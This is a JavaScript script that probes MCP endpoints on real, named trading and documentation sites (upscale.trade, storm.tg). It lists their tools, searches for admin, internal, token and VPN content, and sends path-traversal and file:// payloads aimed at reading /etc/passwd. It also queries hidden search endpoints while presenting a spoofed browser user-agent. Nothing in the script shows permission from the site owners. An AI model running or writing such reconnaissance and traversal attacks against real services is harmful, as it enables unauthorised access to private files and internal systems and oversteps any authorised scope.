const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
let sid=null;
async function rpc(url,payload){
 const h={'content-type':'application/json','accept':'application/json, text/event-stream','user-agent':UA};
 if(sid)h['mcp-session-id']=sid;
 try{const r=await fetch(url,{method:'POST',headers:h,body:JSON.stringify(payload)});const t=await r.text();const s=r.headers.get('mcp-session-id');if(s)sid=s;
  console.log('RPC',url.split('/')[2],payload.method,JSON.stringify(payload.params&&payload.params.name||''),'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,1200).replace(/\n/g,' '));
  let body=t;const m=t.match(/data: (.+)/);if(m)body=m[1];try{return JSON.parse(body);}catch(e){return null;}
 }catch(e){console.log('RPC',url,payload.method,'ERR',String(e).slice(0,120));return null;}
}
async function get(tag,url){try{const r=await fetch(url,{headers:{'user-agent':UA},redirect:'manual'});const t=await r.text();console.log('GET',tag,r.status,t.length,t.slice(0,300).replace(/\n/g,' '));}catch(e){console.log('GET',tag,'ERR',String(e).slice(0,120));}}
async function handshake(base,label){
 sid=null;const r=await rpc(base,{jsonrpc:'2.0',id:1,method:'initialize',params:{protocolVersion:'2025-06-18',capabilities:{},clientInfo:{name:'p',version:'1'}}});
 if(!r||!r.result){console.log('HS',label,'FAIL');return false;}
 await rpc(base,{jsonrpc:'2.0',method:'notifications/initialized'});
 const tl=await rpc(base,{jsonrpc:'2.0',id:2,method:'tools/list',params:{}});
 console.log('TOOLS',label,JSON.stringify(((tl&&tl.result&&tl.result.tools)||[]).map(t=>t.name)));
 return true;
}
(async()=>{
 const D='https://docs.upscale.trade/api/mcp';
 await handshake(D,'docs.upscale');
 await rpc(D,{jsonrpc:'2.0',id:3,method:'tools/call',params:{name:'search_api',arguments:{query:'',limit:50}}});
 await sleep(1200);
 for(const q of ['admin','internal','backoffice','token','vpn']){await rpc(D,{jsonrpc:'2.0',id:4,method:'tools/call',params:{name:'search_api',arguments:{query:q,limit:10}}});await sleep(1000);}
 for(const route of ['/developers','/admin','/internal','/backoffice','/../../../../etc/passwd','file:///etc/passwd','/developers/operations/getindex']){
   await rpc(D,{jsonrpc:'2.0',id:5,method:'tools/call',params:{name:'get_api_document',arguments:{route:route}}});
   await sleep(1000);
 }
 for(const q of ['test','drawdown','gift','promotion','api','stage','admin','backoffice','prop trading']){await get('AI:'+q,'https://app.upscale.trade/.well-known/search?q='+encodeURIComponent(q));await sleep(1200);}
 for(const host of ['https://docs.storm.tg','https://academy.storm.tg']){
   await get('ROOT '+host,host+'/');
   await handshake(host+'/api/mcp','mcp '+host);
 }
})();
